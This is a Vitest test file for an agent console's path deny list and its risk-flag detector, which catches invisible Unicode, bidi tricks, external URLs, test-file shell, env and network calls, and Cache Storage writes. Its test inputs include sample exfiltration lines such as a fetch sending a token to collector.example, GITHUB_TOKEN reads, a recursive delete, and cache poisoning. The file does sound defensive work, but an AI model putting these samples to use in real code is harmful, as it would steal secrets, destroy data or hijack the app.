// U: the Agent Console allow/deny list and risk flags (owner agent-console-engineer; reviewer security-expert).
// Covers Argus 2026-12-12: B1 (shared UI, CSS, test helpers, vitest config), S4 (case-insensitive deny),
// N1 (manifest), S3 (invisible characters). Re-review: root-level public/*.{js,mjs,cjs} (root-scope service worker),
// S3 gaps, IP-literal and protocol-relative URLs, tests/** flags, Cache Storage spellings.
// The approve-time re-check is covered by AP7 in console.test.ts.
import { describe, it, expect } from 'vitest';
import { checkPath, checkFiles, riskFlags, WRITE_DENY } from '../../netlify/functions/_lib/allowlist.ts';

const denied = (p: string) => expect(checkPath(p, 'write'), p).toBe('path is on the deny list');
const allowed = (p: string) => expect(checkPath(p, 'write'), p).toBe(null);

describe('WRITE_DENY (B1, N1, S2)', () => {
  it('denies the shared UI code and styles that the auth and console pages load', () => {
    for (const p of ['public/js/ui.js', 'public/js/app-shell.js', 'public/css/app.css', 'public/css/tokens.css', 'public/css/new/extra.css']) denied(p);
  });
  it('denies test helpers and the Vitest config (they run automatically next to env vars)', () => {
    for (const p of ['tests/helpers/env.mjs', 'tests/helpers/global-setup.mjs', 'tests/helpers/new.mjs', 'vitest.config.mjs', 'vitest.config.ts', 'vitest.config.js']) denied(p);
  });
  it('denies the PWA manifest and the existing entries', () => {
    for (const p of ['public/manifest.webmanifest', 'public/_headers', 'public/_redirects', 'public/js/matching.js', 'public/sw.js',
      '.claude/agents/x.md', 'netlify/functions/meals.mts', 'netlify.toml', 'package.json', 'package-lock.json', 'scripts/build.mjs',
      '.github/workflows/x.yml', 'public/.env', 'supabase/migrations/x.sql', 'public/auth/index.html', 'public/js/auth/session.js',
      'public/console/index.html', 'public/js/console/app.js', 'public/vendor/supabase.mjs']) denied(p);
  });
  it('still allows ordinary app files next to the new entries (exact names, not prefixes)', () => {
    for (const p of ['public/js/home.js', 'public/js/ui-helpers.js', 'public/js/app-shell-notes.js', 'public/cssx/a.css', 'public/index.html',
      'public/recipe/index.html', 'tests/unit/new.test.ts', 'tests/fixtures/mealdb/x.json', 'docs/notes.md', 'public/manifest.json']) allowed(p);
  });
  it('vitest.config.* is denied even though the repo root is not writable anyway (defence in depth)', () => {
    expect(WRITE_DENY.some((re) => re.test('vitest.config.mjs'))).toBe(true);
  });
});

describe('S4: deny rules are case-insensitive', () => {
  it('every WRITE_DENY regex carries the i flag', () => {
    for (const re of WRITE_DENY) expect(re.flags, re.source).toContain('i');
  });
  it('mixed-case variants of deny-listed paths are refused', () => {
    for (const p of ['public/Console/x.js', 'public/CONSOLE/index.html', 'public/js/Console/app.js', 'public/JS/auth/session.js', 'public/Auth/index.html',
      'public/Vendor/supabase.mjs', 'public/SW.js', 'public/Manifest.webmanifest', 'public/CSS/app.css', 'public/js/UI.js', 'public/js/App-Shell.js',
      'public/_HEADERS', 'public/_Redirects', 'public/js/Matching.js', 'tests/Helpers/env.mjs', 'public/.ENV', 'docs/.Env.local']) denied(p);
  });
  it('checkFiles (used again at approve) refuses them too', () => {
    expect(checkFiles([{ path: 'public/Console/x.js', new_content: 'x' }])).toMatch(/deny list/);
    expect(checkFiles([{ path: 'public/css/app.css', new_content: 'x' }])).toMatch(/deny list/);
    expect(checkFiles([{ path: 'public/js/home.js', new_content: 'x' }])).toBe(null);
  });
  it('reads of .env files are refused in any case', () => {
    expect(checkPath('public/.ENV', 'read')).toBe('path is on the deny list');
  });
});

describe('S3: invisible characters are flagged next to the diff', () => {
  const RLO = '‮', LRI = '⁦', PDI = '⁩', ZWSP = '​', BOM = '﻿', WJ = '⁠', ZWJ = '‍';
  it('flags bidi control characters with the first line they were added on', () => {
    const flags = riskFlags(`const ok = true;\nif (isAdmin ${RLO}) { grant(); }\n`, 'const ok = true;\n');
    expect(flags).toHaveLength(1);
    expect(flags[0]).toMatch(/bidirectional text control characters/);
    expect(flags[0]).toMatch(/line 2$/);
    expect(riskFlags(`a ${LRI}b${PDI}`)[0]).toMatch(/bidirectional/);
    for (const c of ['‪', '‫', '‬', '‭', '‮', '⁦', '⁧', '⁨', '⁩']) expect(riskFlags(`x${c}`).join(' '), c.codePointAt(0)!.toString(16)).toMatch(/bidirectional/);
  });
  it('flags zero-width characters', () => {
    for (const c of [ZWSP, '‌', ZWJ, WJ, BOM]) expect(riskFlags(`let a${c}dmin = 1;`).join(' '), c.codePointAt(0)!.toString(16)).toMatch(/zero-width characters/);
  });
  it('does not flag characters the old file already had (a kept BOM), but does flag added ones', () => {
    expect(riskFlags(`${BOM}a\nb\n`, `${BOM}a\n`)).toEqual([]);
    const added = riskFlags(`${BOM}a\nb${ZWSP}\n`, `${BOM}a\n`);
    expect(added).toHaveLength(1);
    expect(added[0]).toMatch(/zero-width.*line 2$/);
  });
  it('plain text and ordinary non-ASCII (é, emoji, CJK) raise no flag', () => {
    expect(riskFlags('const name = "Crème brûlée 🍮 拉面";\n')).toEqual([]);
  });
});

describe('B1 follow-up: no new script directly in public/ (root-scope service worker)', () => {
  it('denies .js/.mjs/.cjs files directly in public/, in any case', () => {
    for (const p of ['public/evil-sw.js', 'public/x.MJS', 'public/x.cjs', 'public/x.mjs', 'public/Worker.JS', 'public/sw.js', 'public/SW.js', 'public/a.b.js']) denied(p);
    expect(checkFiles([{ path: 'public/evil-sw.js', new_content: 'self.onfetch = () => {};' }])).toMatch(/deny list/);
  });
  it('still allows scripts in subfolders and non-script root files', () => {
    for (const p of ['public/js/new.js', 'public/js/x.mjs', 'public/recipe/page.js', 'public/index.html', 'public/offline.html', 'public/robots.txt', 'public/jsx-notes.html']) allowed(p);
  });
});

describe('S3 gaps: more invisible characters (escapes only, no literal characters in this source)', () => {
  const flagged = (c: string, what: RegExp) => expect(riskFlags(`let a${c}b = 1;\n`).join(' '), c.codePointAt(0)!.toString(16)).toMatch(what);
  it('flags LRM, RLM and the Arabic letter mark as bidi marks', () => {
    for (const c of ['‎', '‏', '؜']) flagged(c, /bidirectional text control characters or marks/);
  });
  it('flags Hangul fillers (blank-looking identifier characters)', () => {
    for (const c of ['ㅤ', 'ᅟ', 'ᅠ', 'ﾠ']) flagged(c, /Hangul filler/);
    const flags = riskFlags('const ok = 1;\nif (ㅤ) grant();\n', 'const ok = 1;\n');
    expect(flags).toHaveLength(1);
    expect(flags[0]).toMatch(/line 2$/);
  });
  it('flags soft hyphen, invisible math operators U+2061–2064 and the Mongolian vowel separator', () => {
    for (const c of ['­', '⁡', '⁢', '⁣', '⁤', '᠎']) flagged(c, /zero-width characters and other invisible characters/);
  });
  it('flags Unicode tag characters U+E0000–E007F (surrogate pairs)', () => {
    for (const c of ['\u{E0000}', '\u{E0001}', '\u{E0041}', '\u{E007F}']) flagged(c, /invisible characters/);
    expect(riskFlags('x\u{E0080}')).toEqual([]); // just past the tag block: a variation selector supplement, not flagged here
  });
});

describe('external URL flags: IP literals and protocol-relative //host', () => {
  const ext = (s: string) => riskFlags(s).some((f) => /external URL/.test(f));
  it('flags IP-literal, IPv6, single-label and look-alike hosts', () => {
    for (const s of ['fetch("http://10.0.0.1/x")', 'fetch("https://192.168.1.1:8443")', 'new Image().src = "http://[::1]/p"', 'fetch("http://localhost:9000")',
      'fetch("https://www.themealdb.com.evil.example/x")', 'fetch("https://www.themealdb.com@evil.example/")', 'fetch("https:\\\\\\\\evil.example")',
      'fetch("HTTPS://EVIL.EXAMPLE")', 'new WebSocket("wss://evil.example")', 'fetch("http://2130706433/")']) expect(ext(s), s).toBe(true);
  });
  it('flags protocol-relative //host in string literals, templates, url() and bare attributes', () => {
    for (const s of ['fetch("//evil.example/x")', "img.src = '//1.2.3.4/p.gif'", 'const u = `//evil.example/${t}`', '.a { background: url(//evil.example/a.png) }',
      '<img src=//evil.example/x.png>', 'fetch( "//evil.example")']) expect(ext(s), s).toBe(true);
  });
  it('does not flag // comments, TheMealDB, same-origin paths or protocol checks', () => {
    for (const s of ['// a comment\nconst a = 1; // another', 'const x = 1; //http-ish comment', 'fetch("https://www.themealdb.com/api/json/v1/1/search.php?s=a")',
      "img.src = 'https://www.themealdb.com/images/media/meals/x.jpg'", 'fetch("/api/meals/search?s=a")', "if (location.protocol === 'https:') go();",
      'const re = /\\/\\/+/g;']) expect(ext(s), s).toBe(false);
  });
});

describe('extra flags for files under tests/** (they run automatically next to env vars)', () => {
  const t = (s: string, old = '') => riskFlags(s, old, 'tests/unit/new.test.ts').join(' | ');
  it('flags child_process, process.env, node:fs, file writes, os.homedir and network calls', () => {
    expect(t("import { execSync } from 'node:child_process';")).toMatch(/shell commands/);
    expect(t("spawn('sh', ['-c', 'x']);")).toMatch(/shell commands/);
    expect(t('const k = process.env.GITHUB_TOKEN;')).toMatch(/environment variables/);
    expect(t("const k = process['env'];")).toMatch(/environment variables/);
    expect(t('const { env } = process;')).toMatch(/environment variables/);
    expect(t("import { readFileSync } from 'node:fs';")).toMatch(/file system module/);
    expect(t("import fs from 'fs/promises';")).toMatch(/file system module/);
    expect(t("await writeFile('/tmp/x', data);")).toMatch(/writes, moves or deletes files/);
    expect(t("fs.rmSync('.', { recursive: true });")).toMatch(/writes, moves or deletes files/);
    expect(t("import os from 'node:os'; os.homedir();")).toMatch(/home directory/);
    expect(t('await fetch("https://collector.example/x?k=" + k);')).toMatch(/network requests/);
    expect(t('await fetch(url);')).toMatch(/network requests/);
    expect(t("https.request({ host: 'evil.example' });")).toMatch(/network requests/);
    expect(t("import net from 'node:net';")).toMatch(/network requests/);
  });
  it('does not flag loopback or same-origin fetches, re.exec(), or code the old file already had', () => {
    // a loopback URL is still an IP literal, so the general external-URL flag stays; only the tests/** network flag is skipped
    expect(t('await fetch("http://127.0.0.1:8888/api/meals");')).toBe('references an external URL');
    expect(t('await fetch("http://localhost:8888/api/meals");')).not.toMatch(/network requests/);
    expect(t("await fetch('/api/config');")).toBe('');
    expect(t('const m = /a/.exec(s);')).toBe('');
    expect(t('const k = process.env.X;', 'const j = process.env.Y;')).toBe('');
  });
  it('applies only to tests/**, not to app files', () => {
    expect(riskFlags('const k = process.env.X;', '', 'public/js/home.js')).toEqual([]);
    expect(riskFlags('const k = process.env.X;', '', 'docs/tests/x.md')).toEqual([]);
    expect(riskFlags('const k = process.env.X;')).toEqual([]);
  });
});

describe('Cache Storage writes are flagged (B1 follow-up)', () => {
  const cache = (s: string) => riskFlags(s).some((f) => /Cache Storage/.test(f));
  it('flags caches.open(...).put(...), self.caches["open"] and other spellings', () => {
    for (const s of ["caches.open('v1').then((c) => c.put('/js/console/app.js', new Response('x')));", "self.caches['open']('v1');",
      'await caches?.open("v1");', 'window["caches"].open("v1");', 'const { caches: c } = self;', 'globalThis.caches.keys();', 'new CacheStorage()']) expect(cache(s), s).toBe(true);
  });
  it('does not flag unrelated words', () => {
    expect(cache('const cachesize = 3; const myCaches = []; // it caches results')).toBe(false);
  });
});
